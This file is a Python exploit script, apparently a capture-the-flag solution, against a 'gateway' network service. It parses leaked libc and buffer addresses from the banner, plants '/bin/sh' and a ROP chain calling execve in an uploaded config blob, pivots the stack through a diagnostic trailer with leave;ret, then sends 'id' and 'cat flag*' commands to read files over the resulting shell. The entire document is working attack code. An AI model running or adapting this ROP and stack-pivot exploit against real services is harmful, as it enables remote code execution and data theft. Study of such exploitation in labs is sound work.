import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_execve_argv():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)

    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    pop_rsi = libc_base + 0x2be51
    pop_rdx_rbx = libc_base + 0x904a9
    execve = libc_base + 0xeb080
    leave_ret = libc_base + 0x4da83

    # Command string in blob
    sh_str = b"/bin/sh\x00"
    sh_addr = blob_addr + 0x10
    argv_addr = blob_addr + 0x20

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(sh_str)] = sh_str
    # argv array: [sh_addr, 0]
    blob_data[0x20:0x28] = p64(sh_addr)
    blob_data[0x28:0x30] = p64(0)

    # Fake stack at offset 0x80
    fake_rbp = blob_addr + 0x80
    rop = [
        blob_addr + 0x180,  # dummy RBP
        pop_rdi,
        sh_addr,
        pop_rsi,
        argv_addr,
        pop_rdx_rbx,
        0,
        0,
        execve,
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x80:0x80+len(rop_bytes)] = rop_bytes

    print("[*] Uploading Palace into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    print("[*] Triggering ping with trailer pivot...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    assert len(trailer) == 24
    s.sendall(trailer)

    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"[+] Flushed: {flushed}")

    time.sleep(0.3)
    # Test interactive shell!
    print("[*] Sending commands...")
    s.sendall(b"echo PWNED_VINAI; id; cat flag* /flag* 2>&1\n")

    time.sleep(0.5)
    try:
        res = s.recv(4096)
        print(f"[!] SHELL OUTPUT:\n{res.decode('latin1', errors='replace')}")
    except Exception as e:
        print(f"[-] Recv exc: {e}")
    s.close()

if __name__ == '__main__':
    test_execve_argv()
